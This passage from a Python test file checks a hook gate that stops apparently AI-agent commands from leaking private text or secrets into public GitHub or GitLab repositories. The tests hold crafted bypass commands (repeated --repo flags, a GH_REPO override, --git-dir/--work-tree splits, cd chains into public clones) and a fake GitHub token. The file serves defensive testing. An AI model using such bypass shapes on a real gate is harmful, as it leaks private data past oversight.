    def test_gh_pr_create_no_repo_cwd_private_downgrades(self, private_cfg: Path, private_repo: Path) -> None:
        # gh pr create with no --repo falls back to CWD; private CWD -> downgrade.
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --title x",
                "acmewidget fix",
                private_repo,
            )
            is True
        )

    def test_secret_in_body_blocks_carve_out(self, private_cfg: Path, private_repo: Path) -> None:
        body = "token is ghp_" + "a" * 36
        assert publish_surface.carve_out_applies("Bash", 'git commit -m "x"', body, private_repo) is False

    def test_unresolved_body_sentinel_blocks_carve_out(self, private_cfg: Path, private_repo: Path) -> None:
        assert (
            publish_surface.carve_out_applies("Bash", "git commit -F /missing.txt", FAIL_CLOSED_SENTINEL, private_repo)
            is False
        )

    def test_public_repo_commit_does_not_downgrade(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, ["example-org"])
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:some/public-repo.git")
        # No probe tool resolvable -> unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert publish_surface.carve_out_applies("Bash", 'git commit -m "x"', "acmewidget", repo) is False

    def test_non_bash_tool_does_not_downgrade(self, private_cfg: Path, private_repo: Path) -> None:
        verdict = publish_surface.carve_out_applies("Write", "git commit", "acmewidget", private_repo)
        assert verdict is False

    # SAFETY TEST (the spoof): a crafted command that lists a private repo
    # FIRST and a PUBLIC repo LAST resolves (last-wins, like gh/glab) to the
    # PUBLIC repo, so the carve-out MUST NOT apply -- it stays hard-blocked.
    # Reading the first flag would leak the quoted text to public teatree.
    def test_repeated_repo_private_then_public_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        # No probe tool -> the trailing public slug is unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo example-org/app --repo souliane/teatree --title x",
                "acmewidget fix",
                private_cwd,
            )
            is False
        )

    def test_repeated_repo_public_then_private_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Reverse of the spoof: public FIRST, private LAST -> effective target
        # is the private repo (last-wins) -> downgrade. Proves last-wins both ways.
        _config(tmp_path, ["example-org"])
        unrelated_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo souliane/teatree --repo example-org/app --title x",
                "acmewidget fix",
                unrelated_cwd,
            )
            is True
        )

    def test_mixed_forms_public_equals_then_private_short_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # ``--repo=teatree -R example-org/...`` -> the short
        # ``-R`` private slug is LAST -> wins -> downgrade.
        _config(tmp_path, ["example-org"])
        unrelated_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo=souliane/teatree -R example-org/app --title x",
                "acmewidget fix",
                unrelated_cwd,
            )
            is True
        )

    def test_mixed_forms_private_short_then_public_equals_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # ``-R example-org/... --repo=teatree`` -> the public
        # ``--repo=`` slug is LAST -> wins -> stays hard-blocked.
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create -R example-org/app --repo=souliane/teatree --title x",
                "acmewidget fix",
                private_cwd,
            )
            is False
        )

    # SAFETY TEST (the GH_REPO env leak): gh resolves its target from the
    # GH_REPO env var when no --repo flag is given. A public GH_REPO + a
    # flagless ``gh pr create`` from a PRIVATE CWD must NOT carve out -- gh
    # posts to the PUBLIC GH_REPO, so the quoted text would leak. The hook
    # MUST honour GH_REPO BEFORE the CWD fallback, mirroring gh.
    def test_gh_env_repo_public_with_private_cwd_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        # No probe tool -> the public GH_REPO slug is unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.setenv("GH_REPO", "souliane/teatree")
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --body x",
                "acmewidget fix",
                private_cwd,
            )
            is False
        )

    def test_gh_env_repo_private_with_unknown_cwd_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # GH_REPO points at a known-private repo, no --repo flag -> the env
        # target wins over the CWD fallback -> downgrade.
        _config(tmp_path, ["example-org"])
        unknown_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unknown-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.setenv("GH_REPO", "example-org/app")
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --body x",
                "acmewidget fix",
                unknown_cwd,
            )
            is True
        )

    def test_gh_env_repo_unset_falls_back_to_cwd(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # GH_REPO unset -> behaviour is exactly the CWD fallback: a private
        # CWD with no --repo flag downgrades, as before this fix.
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.delenv("GH_REPO", raising=False)
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --body x",
                "acmewidget fix",
                private_cwd,
            )
            is True
        )

    def test_explicit_repo_flag_wins_over_gh_env_repo(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # An explicit ``--repo`` always wins over GH_REPO (gh ignores the env
        # var when the flag is present). ``--repo teatree`` (public)
        # + GH_REPO private -> the flag's public target wins -> stays blocked.
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.setenv("GH_REPO", "example-org/app")
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo souliane/teatree --body x",
                "acmewidget fix",
                private_cwd,
            )
            is False
        )

    def test_glab_ignores_gh_env_repo_and_falls_back_to_cwd(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # glab does NOT honour GH_REPO. A flagless ``glab mr create`` with a
        # public GH_REPO exported must IGNORE GH_REPO and use the CWD origin.
        # Private CWD -> downgrade (GH_REPO public is irrelevant to glab).
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.setenv("GH_REPO", "souliane/teatree")
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "glab mr create --title x",
                "acmewidget fix",
                private_cwd,
            )
            is True
        )

    # The over-block this fix targets: a sub-agent's ``git -C <private>
    # commit`` runs from an ambient hook cwd that has reset away from the
    # worktree. The carve-out must resolve the EFFECTIVE worktree from the
    # command's own ``-C`` flag, not the wrong ambient cwd.
    def test_git_dash_c_private_worktree_downgrades_despite_ambient_cwd(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        private_worktree = _repo_with_remote(tmp_path / "wt", "git@gitlab.com:example-org/app.git")
        # The ambient hook cwd is an UNRELATED dir with no private origin --
        # simulating the sub-agent shell's reset to ~/workspace.
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git -C {private_worktree} commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is True
        )

    # SAFETY TEST: ``git -C <public-worktree> commit`` must STAY hard-blocked.
    # The resolver reads the real dir's origin (public), so the carve-out does
    # not apply -- widening must never let a public-repo commit downgrade.
    def test_git_dash_c_public_worktree_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        public_worktree = _repo_with_remote(tmp_path / "wt", "git@github.com:souliane/teatree.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@gitlab.com:example-org/app.git")
        # No probe tool -> the public worktree's slug is unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git -C {public_worktree} commit -m "acmewidget"',
                "acmewidget",
                ambient_cwd,
            )
            is False
        )

    # A ``-C`` dir that is not inside ANY git repo is a genuinely-unresolvable
    # LOCAL commit: git itself rejects a commit outside a repo, so it cannot
    # leak. The commit BODY fails OPEN (downgrade), never over-blocking a
    # legitimate local commit -- distinct from a resolvable-PUBLIC target,
    # which still hard-blocks (see the ``-C <public repo>`` test below).
    def test_git_dash_c_dir_not_in_any_repo_fails_open(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, ["example-org"])
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                'git -C /nonexistent/worktree commit -m "acmewidget"',
                "acmewidget",
                ambient_cwd,
            )
            is True
        )

    # SAFETY TEST: a ``-C`` dir that RESOLVES to a PUBLIC repo stays
    # hard-blocked. Fail-open is ONLY for a dir inside no repo at all, never
    # for a resolvable-public target.
    def test_git_dash_c_public_repo_stays_hard_blocked(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, ["example-org"])
        public_worktree = _repo_with_remote(tmp_path / "wt", "git@github.com:souliane/teatree.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@gitlab.com:example-org/app.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git -C {public_worktree} commit -m "acmewidget"',
                "acmewidget",
                ambient_cwd,
            )
            is False
        )

    def test_plain_git_commit_in_private_cwd_still_downgrades(self, private_cfg: Path, private_repo: Path) -> None:
        # No -C flag -> the cwd fallback is used unchanged. A plain ``git
        # commit`` in a private worktree cwd still downgrades (no regression).
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                'git commit -m "acmewidget refinery"',
                "acmewidget refinery",
                private_repo,
            )
            is True
        )

    def test_git_dash_c_secret_in_body_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # A secret hard-blocks regardless of repo privacy or the -C target.
        _config(tmp_path, ["example-org"])
        private_worktree = _repo_with_remote(tmp_path / "wt", "git@gitlab.com:example-org/app.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        body = "token is ghp_" + "a" * 36
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f"git -C {private_worktree} commit -F /tmp/msg",
                body,
                ambient_cwd,
            )
            is False
        )

    # SAFETY TEST (the leak): ``--git-dir <PUBLIC> --work-tree <PRIVATE>``.
    # The commit LANDS in the public git-dir; ``--work-tree`` only sets the
    # working tree and never selects the repo. So the carve-out MUST NOT
    # apply -- the quoted text would egress to public history. Treating the
    # three flags as interchangeable last-wins resolves the private work-tree
    # and downgrades, which is the leak this fix closes.
    def test_public_git_dir_private_work_tree_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        public_git_dir = _repo_with_remote(tmp_path / "pub", "git@github.com:souliane/teatree.git")
        private_work_tree = _repo_with_remote(tmp_path / "priv", "git@gitlab.com:example-org/app.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git --git-dir={public_git_dir}/.git --work-tree={private_work_tree} commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is False
        )

    # SAFETY TEST (order-independence): the same leak with ``--work-tree``
    # BEFORE ``--git-dir`` must ALSO stay hard-blocked. Proves the fix is a
    # model fix (repo identity comes from git-dir/-C only) not an ordering
    # patch that depends on which flag appears last.
    def test_private_work_tree_before_public_git_dir_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        public_git_dir = _repo_with_remote(tmp_path / "pub", "git@github.com:souliane/teatree.git")
        private_work_tree = _repo_with_remote(tmp_path / "priv", "git@gitlab.com:example-org/app.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git --work-tree={private_work_tree} --git-dir={public_git_dir}/.git commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is False
        )

    # The commit lands in the PRIVATE git-dir, so the carve-out correctly
    # applies despite a PUBLIC work-tree -- ``--work-tree`` never selects the
    # repo, and the git-dir's origin is what governs the privacy decision.
    def test_private_git_dir_public_work_tree_downgrades(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, ["example-org"])
        private_git_dir = _repo_with_remote(tmp_path / "priv", "git@gitlab.com:example-org/app.git")
        public_work_tree = _repo_with_remote(tmp_path / "pub", "git@github.com:souliane/teatree.git")
        ambient_cwd = _repo_with_remote(tmp_path / "ambient", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git --git-dir={private_git_dir}/.git --work-tree={public_work_tree} commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is True
        )

    # REGRESSION: a sub-agent's ``git -C <RELATIVE worktree>`` commit.
    # The ambient hook cwd has reset away from the worktree to a SIBLING repo,
    # and the in-command ``-C`` value is RELATIVE to that ambient cwd -- the
    # form a worktree path takes when written relative to the workspace root.
    # A relative target must be anchored on the AMBIENT cwd, not the cold
    # hook's process cwd (which is outside any repo). Without the anchor, the
    # relative ``-C`` resolves to a path in no git repo and the carve-out
    # FAIL-OPENS for the wrong reason; here the resolved repo is allowlisted
    # PRIVATE, so the carve-out must apply (downgrade) deterministically.
    def test_relative_dash_c_private_target_anchored_on_ambient_cwd_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        workspace = tmp_path / "workspace"
        workspace.mkdir()
        # The ambient hook cwd is a SIBLING repo (public/unrelated), NOT the
        # private worktree the relative ``-C`` names.
        ambient_cwd = _repo_with_remote(workspace / "public-sibling", "git@github.com:some/public-sibling.git")
        # The real target worktree (resolved relative to the AMBIENT cwd) is a
        # private allowlisted repo, a sibling under workspace.
        _repo_with_remote(workspace / "priv-worktree", "git@gitlab.com:example-org/app.git")
        # DECOY at the PROCESS-cwd-relative location: a PUBLIC repo at the same
        # ``../priv-worktree`` relative path. If the gate (wrongly) anchored the
        # relative ``-C`` on the process cwd, it would resolve HERE -> public ->
        # hard-block, so this test fails unless the anchor uses the AMBIENT cwd.
        process_cwd = tmp_path / "process" / "cwd"
        process_cwd.mkdir(parents=True)
        _repo_with_remote(tmp_path / "process" / "priv-worktree", "git@github.com:souliane/teatree.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.chdir(process_cwd)
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                'git -C ../priv-worktree commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is True
        )

    # REGRESSION -- the load-bearing LEAK direction. The ambient hook
    # cwd is an allowlisted PRIVATE repo, but the in-command relative ``-C``
    # names a PUBLIC sibling worktree the commit actually lands in. Anchoring
    # the relative target on the ambient cwd resolves it to the PUBLIC repo, so
    # the carve-out must NOT apply -- the quoted commit to the public repo
    # stays HARD-BLOCKED. (Before the anchor, the relative path resolved to no
    # repo at the process cwd and FAIL-OPENED, allowing a public leak.)
    def test_relative_dash_c_public_target_from_private_ambient_cwd_stays_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        workspace = tmp_path / "workspace"
        workspace.mkdir()
        # Ambient cwd is a PRIVATE allowlisted repo.
        ambient_cwd = _repo_with_remote(workspace / "priv-sibling", "git@gitlab.com:example-org/app.git")
        # The real target worktree is a PUBLIC sibling under workspace.
        _repo_with_remote(workspace / "public-worktree", "git@github.com:souliane/teatree.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        (tmp_path / "non-git-process-cwd").mkdir()
        monkeypatch.chdir(tmp_path / "non-git-process-cwd")
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                'git -C ../public-worktree commit -m "acmewidget refinery"',
                "acmewidget refinery",
                ambient_cwd,
            )
            is False
        )


class TestLeadingCdNamesTheLandingRepo:
    """A ``cd ~/<repo> && git commit`` decides privacy against the repo it NAMES.

    ``leading_cd_dir`` used to return ``~/<repo>`` verbatim. ``Path("~/repo")``
    is not absolute, so ``resolve_commit_dir`` anchored it on the ambient hook
    cwd and ``git_root_for_dir`` walked UP from the resulting nonexistent path
    onto whichever repo the SESSION happened to sit in — the carve-out then
    graded a wrong subject that reads exactly like a right one.

    Each case pairs the ``~`` spelling with the ABSOLUTE spelling of the SAME
    ship: the two must agree, whichever way the verdict falls. The pair is the
    point — an assertion on the ``~`` form alone cannot tell a fixed resolver
    from a gate that simply stopped downgrading.
    """

    @staticmethod
    def _home_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str, remote: str) -> Path:
        home = home_under(tmp_path)
        monkeypatch.setenv("HOME", str(home))
        return _repo_with_remote(home / name, remote)

    def test_tilde_ship_of_a_public_repo_is_not_downgraded_by_a_private_session(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The LEAK direction: the session sits in the private repo, the commit
        # lands in a PUBLIC one. The walk-up answered "private" and downgraded.
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        ship = self._home_repo(tmp_path, monkeypatch, "skills-repo", f"git@github.com:{_PUBLIC_SLUG}.git")
        session = _repo_with_remote(tmp_path / "session", _PRIV_REMOTE)
        verdicts = [
            publish_surface.carve_out_applies("Bash", command, _TERM, session)
            for command in (f'cd ~/skills-repo && git commit -m "{_TERM}"', f'cd {ship} && git commit -m "{_TERM}"')
        ]
        assert verdicts == [False, False]

    def test_tilde_ship_of_a_private_repo_is_still_downgraded_from_a_public_session(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The OVER-BLOCK direction, and the grant control: the same mechanism
        # refused a legitimate private commit whenever the session sat in a
        # public repo. The carve-out must still GRANT here.
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        ship = self._home_repo(tmp_path, monkeypatch, "product", _PRIV_REMOTE)
        session = _repo_with_remote(tmp_path / "session", f"git@github.com:{_PUBLIC_SLUG}.git")
        verdicts = [
            publish_surface.carve_out_applies("Bash", command, _TERM, session)
            for command in (f'cd ~/product && git commit -m "{_TERM}"', f'cd {ship} && git commit -m "{_TERM}"')
        ]
        assert verdicts == [True, True]

    def test_leading_cd_that_lands_nowhere_is_the_fail_closed_sentinel(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # An unexpanded ``$VAR`` / a typo names a dir that does not exist, so the
        # ``cd`` fails and the command commits nowhere. It must NOT resolve to the
        # ambient session repo — the same sentinel an unpinnable ``-C`` yields.
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        session = _repo_with_remote(tmp_path / "session", _PRIV_REMOTE)
        command = f'cd $WORKTREE && git commit -m "{_TERM}"'
        assert _commit_repo_dir.resolve_commit_dir(command, session) == publish_surface.UNRESOLVABLE_REPO_DIR
        assert publish_surface.carve_out_applies("Bash", command, _TERM, session) is False

    def test_leading_cd_dir_expands_the_tilde_the_shell_would_have(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("HOME", str(tmp_path))
        assert _commit_repo_dir.leading_cd_dir("cd ~/wt && git commit -m x") == str(tmp_path / "wt")
        assert _commit_repo_dir.leading_cd_dir("cd ~/a && cd b && git commit -m x") == str(tmp_path / "a" / "b")


class TestSegmentCwdsTracksEveryCd:
    """``segment_cwds`` answers WHERE each segment runs, not where the command started.

    Resolving ONE dir for the whole command -- the leading ``cd``, or the ambient hook
    cwd -- grades every later segment against the FIRST dir, so a second ``cd`` into
    another repo publishes under the first one's verdict. The fail-closed answer is
    ``None``, which every consumer reads as "no provable destination" and scans on.
    """

    def test_each_segment_gets_the_dir_bash_would_run_it_in(self, tmp_path: Path) -> None:
        first, second = tmp_path / "first", tmp_path / "second"
        first.mkdir()
        second.mkdir()
        command = f"cd {first} && glab mr create --title x && cd {second} && gh issue create --title y"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path, first, first, second]

    def test_a_cd_onto_no_real_directory_poisons_the_rest(self, tmp_path: Path) -> None:
        command = f"cd {tmp_path / 'missing'} && gh issue create --title y"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path, None]

    def test_navigation_after_a_subshell_opener_is_unprovable(self, tmp_path: Path) -> None:
        # The lexer emits ``(`` but glues ``)`` onto its neighbour, so the group's
        # extent -- and whether the inner ``cd`` survives it -- cannot be read back.
        inner = tmp_path / "inner"
        inner.mkdir()
        command = f"glab mr create --title x && (cd {inner} && gh issue create --title y)"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path, tmp_path, None]

    def test_a_subshell_with_no_navigation_leaves_the_cwd_alone(self, tmp_path: Path) -> None:
        # The guard is scoped to navigation: a command that never moves the shell has
        # no scope to lose, so parentheses alone must not cost a provable dir.
        command = "(gh issue create --title y)"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path]

    def test_a_relative_cd_hangs_off_the_running_dir(self, tmp_path: Path) -> None:
        nested = tmp_path / "outer" / "inner"
        nested.mkdir(parents=True)
        command = f"cd {tmp_path / 'outer'} && cd inner && gh issue create --title y"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path, tmp_path / "outer", nested]

    def test_popd_names_no_dir_so_it_is_unprovable(self, tmp_path: Path) -> None:
        command = "popd && gh issue create --title y"

        assert _commit_repo_dir.segment_cwds(command, tmp_path) == [tmp_path, None]


class TestCarveOutSeesTheRepoTheChainNavigatedInto:
    """A ``cd`` into a PUBLIC clone must defeat the private-post downgrade.

    ``carve_out_applies`` proves the whole command is a pure PRIVATE post. Resolving a
    flagless post's target from the RAW ambient cwd let a command that starts in the
    private repo and ``cd``s into a public clone inherit the private verdict -- the
    gate correctly refused to skip, and the carve-out then downgraded the block anyway.
    """

    def test_a_post_from_a_navigated_public_clone_is_not_downgraded(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        session = _repo_with_remote(tmp_path / "session", _PRIV_REMOTE)
        public = _repo_with_remote(tmp_path / "public", f"git@github.com:{_PUBLIC_SLUG}.git")
        command = f'cd {public} && gh issue create --title t --body "{_TERM}"'

        assert publish_surface.carve_out_applies("Bash", command, _TERM, session) is False

    def test_the_same_post_without_the_cd_is_still_downgraded(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The grant control: the assertion above is False because the chain LEFT the
        # private repo, not because this fixture can no longer downgrade anything.
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        session = _repo_with_remote(tmp_path / "session", _PRIV_REMOTE)
        command = f'gh issue create --title t --body "{_TERM}"'

        assert publish_surface.carve_out_applies("Bash", command, _TERM, session) is True

    def test_a_commit_chained_with_a_navigated_public_post_keeps_the_block(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The same defect through the commit chain proof, whose per-segment target
        # check shares the resolver: the ``cd`` segment is publish-inert, so only the
        # post's own dir can tell the gate the chain left the private repo.
        _config(tmp_path, [_PRIV_NS])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        session = _repo_with_remote(tmp_path / "session", _PRIV_REMOTE)
        public = _repo_with_remote(tmp_path / "public", f"git@github.com:{_PUBLIC_SLUG}.git")
        command = f'git commit -m "{_TERM}" && cd {public} && gh issue create --title t --body "{_TERM}"'

        assert publish_surface.carve_out_applies("Bash", command, _TERM, session) is False


# Slugs used across the golden corpus: the PRIVATE namespace is injected into
# the tmp allowlist; the PUBLIC slug is this repo, deliberately NOT allowlisted.
_PRIV_NS = "example-org"
_PRIV_SLUG = f"{_PRIV_NS}/app"
_PUBLIC_SLUG = "souliane/teatree"
_PRIV_REMOTE = f"git@gitlab.com:{_PRIV_SLUG}.git"
_UNKNOWN_REMOTE = "git@github.com:some/unknown-repo.git"
_TERM = "acmewidget"
_FAKE_SECRET = "ghp_" + "a" * 36


class _CorpusRow(NamedTuple):
    """One golden-corpus case: command + body and the CWD remote.

    The expected verdict is implicit in which tuple the row lives in
    (``_MUST_ALLOW`` => downgrade, ``_MUST_DENY`` => hard-block), so there is
    no boolean field to pass positionally.
    """

    case: str
    command: str
    payload: str
    cwd_remote: str


# must-ALLOW: a private-target post/commit PROVES pure and downgrades to warn.
# These are the over-block dimension of the prove-pure inversion -- every legit
# private-post shape the factory and user actually use (prefixed / env / cd-
# prefixed posting verbs, a private READ chained after a post, a flag VALUE
# whose prose contains the word ``gh``/``glab`` or a quoted ``sh -c`` string)
# must still downgrade, else the allowlist over-blocks legitimate work.
_MUST_ALLOW: tuple[_CorpusRow, ...] = (
    _CorpusRow("A1", f'gh issue create --repo {_PRIV_SLUG} --body "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow("A2", f'cd /x && gh issue create --repo {_PRIV_SLUG} --body "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow("A3", f'ENV=1 gh issue create --repo {_PRIV_SLUG} --body "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow("A4", f'gh issue create --body "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow("A5", f"cd sub && gh pr create --repo {_PRIV_SLUG} --body x", _TERM, _PRIV_REMOTE),
    _CorpusRow("A6", f'git commit -m "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow("A7", f'glab mr create --repo {_PRIV_SLUG} --description "{_TERM}"', _TERM, _PRIV_REMOTE),
    _CorpusRow(
        "A8",
        f'gh issue create --repo {_PRIV_SLUG} --body "see (gh issue 5) and glab notes here"',
        _TERM,
        _PRIV_REMOTE,
    ),
    _CorpusRow(
        "A9",
        f'gh issue create --repo {_PRIV_SLUG} --title "refs (gh issue 5) glab note" --body "{_TERM}"',
        _TERM,
        _PRIV_REMOTE,
    ),
    _CorpusRow(
        "A10",
        f"gh issue create --repo {_PRIV_SLUG} --body ok && gh issue create --repo {_PRIV_SLUG} --body ok2",
        _TERM,
        _PRIV_REMOTE,
    ),
    _CorpusRow(
        "A11",
        f"gh issue create --repo {_PRIV_SLUG} --body ok && gh issue view 5 --repo {_PRIV_SLUG}",
        _TERM,
        _PRIV_REMOTE,
    ),
    _CorpusRow(
        "A12",
        f"gh issue create --repo {_PRIV_SLUG} --body ok && gh pr comment 5 --repo {_PRIV_SLUG} --body ok2",
        _TERM,
        _PRIV_REMOTE,
    ),
    # A13-A14: a private commit whose CHAINED ``git add`` stages a path holding
    # a forge marker MID-WORD (``playwright`` carries ``gh``; so do ``insight``,
    # ``night``, ``weight``). Staging such a path is not a forge invocation, so
    # the chained-segment proof must hold and the private-repo commit must still
    # downgrade -- the e2e-subtree over-block.
    _CorpusRow(
        "A13",
        f'git add e2e/playwright/widget-order/spec.spec.ts && git commit -m "{_TERM}"',
        _TERM,
        _PRIV_REMOTE,
    ),
    _CorpusRow(
        "A14",
        f'git add docs/insight/night-flight.md && git commit -m "{_TERM}"',
        _TERM,
        _PRIV_REMOTE,
    ),
)

# must-DENY: the load-bearing leak guards -- anything the prove-pure proof
# cannot prove is a pure private post stays hard-blocked. A public/unknown
# target, a raw-REST segment, a secret, a chained public posting segment, the
